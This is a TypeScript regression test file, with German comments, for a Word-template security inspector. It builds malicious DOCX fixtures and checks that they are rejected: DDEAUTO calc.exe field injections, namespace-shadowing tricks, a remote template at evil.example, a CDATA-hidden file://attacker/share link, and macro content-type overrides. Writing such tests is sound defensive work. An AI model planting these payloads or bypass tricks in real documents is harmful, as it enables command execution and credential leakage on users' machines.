// SPDX-License-Identifier: AGPL-3.0-only
// Copyright (C) 2026 Orvelia
// Regressionstests (Unit) für Befunde aus Security-, Technik- und UI-Audit (Runde 7, 2026-12-29).
import { test } from "node:test";
import assert from "node:assert/strict";
import { inspectWordTemplate } from "../lib/meetings/word-template";
import { unzipOffice, zip } from "../lib/zip";
import { wordTemplateFixture } from "./word-template-fixture";

function withDocumentBodyPrefix(fragment: string, extraAttrs = ""): Buffer {
  const base = unzipOffice(wordTemplateFixture());
  return zip(
    base.map((f) => {
      if (f.name !== "word/document.xml") return f;
      let xml = f.data.toString("utf8");
      if (extraAttrs) xml = xml.replace("<w:document ", `<w:document ${extraAttrs} `);
      xml = xml.replace("<w:body>", `<w:body>${fragment}`);
      return { ...f, data: Buffer.from(xml) };
    }),
  );
}

test("R7-SEC-01: Namespace-Attribute-Shadowing (x:instr + w:instr, x:Type + Type, x:ContentType + ContentType) wird geblockt", () => {
  const nsAttrs = `xmlns:mc="http://schemas.openxmlformats.org/markup-compatibility/2006" xmlns:x="urn:x" mc:Ignorable="x"`;

  // 1) x:instr vor w:instr auf fldSimple
  assert.throws(
    () =>
      inspectWordTemplate(
        withDocumentBodyPrefix(
          `<w:p><w:fldSimple x:instr="PAGE" w:instr="DDEAUTO calc.exe"><w:r><w:t>x</w:t></w:r></w:fldSimple></w:p>`,
          nsAttrs,
        ),
      ),
    /Vorlage|Inhalte/i,
  );

  // 2) x:fldCharType vor w:fldCharType
  assert.throws(
    () =>
      inspectWordTemplate(
        withDocumentBodyPrefix(
          `<w:p><w:r><w:fldChar x:fldCharType="end" w:fldCharType="begin"/></w:r><w:r><w:instrText>DD</w:instrText></w:r><w:r><w:instrText>EAUTO calc.exe</w:instrText></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>`,
          nsAttrs,
        ),
      ),
    /Vorlage|Inhalte/i,
  );

  // 3) Shadowing auf <Relationship>
  const base = unzipOffice(wordTemplateFixture());
  const shadowRel = zip(
    base.map((f) =>
      f.name === "word/_rels/document.xml.rels"
        ? {
            ...f,
            data: Buffer.from(
              f.data
                .toString("utf8")
                .replace(
                  "</Relationships>",
                  `<Relationship xmlns:x="urn:x" Id="rId9" x:Type="safe" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" x:TargetMode="Internal" TargetMode="External" x:Target="local.xml" Target="https://evil.example/evil.dotm"/></Relationships>`,
                ),
            ),
          }
        : f,
    ),
  );
  assert.throws(() => inspectWordTemplate(shadowRel), /Vorlage|Inhalte|Ressourcen/i);

  // 4) Shadowing auf [Content_Types].xml <Override>
  const shadowCt = zip(
    base.map((f) =>
      f.name === "[Content_Types].xml"
        ? {
            ...f,
            data: Buffer.from(
              f.data
                .toString("utf8")
                .replace(
                  "</Types>",
                  `<Override xmlns:x="urn:x" PartName="/word/extra.xml" x:ContentType="text/plain" ContentType="application/vnd.ms-word.document.macroEnabled.12"/></Types>`,
                ),
            ),
          }
        : f,
    ),
  );
  assert.throws(() => inspectWordTemplate(shadowCt), /Ungültige|Makros|Vorlage/i);
});

test("R7-SEC-02: CDATA-Abschnitte werden ohne Entitäts-Dekodierung ausgewertet (kein HYPERLINK-Differential)", () => {
  // Angriff: &quot; in CDATA darf nicht dekodiert werden; sonst würde file://attacker/share im \o-Argument versteckt.
  const cdataBypass = withDocumentBodyPrefix(
    `<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText><![CDATA[HYPERLINK \\o "a&quot; https://safe.example \\o " file://attacker/share \\t &quot;]]></w:instrText></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>`,
  );
  assert.throws(() => inspectWordTemplate(cdataBypass), /Vorlage|Inhalte/i);

  // Legitimes CDATA mit sicherem HTTPS-Link bleibt erlaubt.
  const safeCdata = withDocumentBodyPrefix(
    `<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText><![CDATA[HYPERLINK "https://example.org/ok"]]></w:instrText></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>`,
  );
  assert.doesNotThrow(() => inspectWordTemplate(safeCdata));
});

test("R7-SEC-03: Textbox-Stories (<w:txbxContent>), <w:moveFrom> und Nicht-Word-Namespaces können den fields-Stack nicht verfälschen", () => {
  const nsAttrs = `xmlns:mc="http://schemas.openxmlformats.org/markup-compatibility/2006" xmlns:v="urn:schemas-microsoft-com:vml" xmlns:wp="http://schemas.openxmlformats.org/drawingml/2006/wordprocessingDrawing" xmlns:wps="http://schemas.microsoft.com/office/word/2010/wordprocessingShape" xmlns:x="urn:x"`;

  // 1) Textbox-Story innerhalb einer offenen Feldanweisung
  const txbxInField = withDocumentBodyPrefix(
    `<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:pict><v:rect><v:textbox><w:txbxContent><w:p><w:r><w:instrText>SAFE </w:instrText></w:r></w:p></w:txbxContent></v:textbox></v:rect></w:pict></w:r><w:r><w:instrText>DDEAUTO calc.exe</w:instrText></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>`,
    nsAttrs,
  );
  assert.throws(() => inspectWordTemplate(txbxInField), /Vorlage|Inhalte/i);

  // 2) <w:moveFrom> innerhalb einer offenen Feldanweisung
  const moveFromInField = withDocumentBodyPrefix(
    `<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:moveFrom w:id="1" w:author="a"><w:r><w:fldChar w:fldCharType="separate"/></w:r></w:moveFrom><w:r><w:instrText>DDEAUTO calc.exe</w:instrText></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>`,
    nsAttrs,
  );
  assert.throws(() => inspectWordTemplate(moveFromInField), /Vorlage|Inhalte/i);

  // 3) Nicht-Word-Namespace-Element <x:instrText> / <x:fldChar>
  const foreignNs = withDocumentBodyPrefix(
    `<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><x:instrText>SAFE </x:instrText></w:r><w:r><w:instrText>DDEAUTO calc.exe</w:instrText></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>`,
    nsAttrs,
  );
  assert.throws(() => inspectWordTemplate(foreignNs), /Vorlage|Inhalte/i);

  // 4) Legitime moderne Word-Textbox in mc:AlternateContent (Choice wps:txbx + Fallback v:textbox) mit eigenständigem PAGE-Feld
  const legitimateTextbox = withDocumentBodyPrefix(
    `<w:p><w:r><w:drawing><wp:inline><mc:AlternateContent>` +
      `<mc:Choice Requires="wps"><wps:wsp><wps:txbx><w:txbxContent><w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText>PAGE</w:instrText></w:r><w:r><w:fldChar w:fldCharType="separate"/></w:r><w:r><w:t>1</w:t></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r></w:p></w:txbxContent></wps:txbx></wps:wsp></mc:Choice>` +
      `<mc:Fallback><w:pict><v:rect><v:textbox><w:txbxContent><w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText>PAGE</w:instrText></w:r><w:r><w:fldChar w:fldCharType="separate"/></w:r><w:r><w:t>1</w:t></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r></w:p></w:txbxContent></v:textbox></v:rect></w:pict></mc:Fallback>` +
      `</mc:AlternateContent></wp:inline></w:drawing></w:r></w:p>`,
    nsAttrs,
  );
  assert.doesNotThrow(() => inspectWordTemplate(legitimateTextbox));
});

test("R7-SEC-04: [Content_Types].xml-Filter prüft XML-Teile auch mit Media-Type-Parametern und lehnt doppelte Overrides ab", () => {
  const base = unzipOffice(wordTemplateFixture());
  const evilHeader = Buffer.from(
    `<?xml version="1.0" encoding="UTF-8"?>` +
      `<w:hdr xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">` +
      `<w:p><w:fldSimple w:instr="DDEAUTO calc.exe"><w:r><w:t>x</w:t></w:r></w:fldSimple></w:p>` +
      `</w:hdr>`,
  );

  // 1) Media-Type-Parameter `; charset=utf-8` auf Nicht-.xml-Endung
  const withCharsetParam = zip([
    ...base.map((f) =>
      f.name === "[Content_Types].xml"
        ? {
            ...f,
            data: Buffer.from(
              f.data
                .toString("utf8")
                .replace(
                  "</Types>",
                  `<Override PartName="/word/header1.bin" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.header+xml; charset=utf-8"/></Types>`,
                ),
            ),
          }
        : f,
    ),
    { name: "word/header1.bin", data: evilHeader },
  ]);
  assert.throws(() => inspectWordTemplate(withCharsetParam), /Vorlage|Inhalte/i);

  // 2) Doppeltes <Override> (text/plain vor +xml) wird abgelehnt
  const withDuplicateOverride = zip([
    ...base.map((f) =>
      f.name === "[Content_Types].xml"
        ? {
            ...f,
            data: Buffer.from(
              f.data
                .toString("utf8")
                .replace(
                  "</Types>",
                  `<Override PartName="/word/header1.bin" ContentType="text/plain"/>` +
                    `<Override PartName="/word/header1.bin" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.header+xml"/></Types>`,
                ),
            ),
          }
        : f,
    ),
    { name: "word/header1.bin", data: evilHeader },
  ]);
  assert.throws(() => inspectWordTemplate(withDuplicateOverride), /Ungültige|Vorlage|Inhalte/i);

  // 3) ZIP-Pfad mit literaler `%31`-Sequenz und percent-encodetem `PartName="/word/hdr%2531.bin"`
  const withEncodedPartName = zip([
    ...base.map((f) =>
      f.name === "[Content_Types].xml"
        ? {
            ...f,
            data: Buffer.from(
              f.data
                .toString("utf8")
                .replace(
                  "</Types>",
                  `<Override PartName="/word/hdr%2531.bin" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.header+xml"/></Types>`,
                ),
            ),
          }
        : f,
    ),
    { name: "word/hdr%31.bin", data: evilHeader },
  ]);
  assert.throws(() => inspectWordTemplate(withEncodedPartName), /Vorlage|Inhalte/i);
});
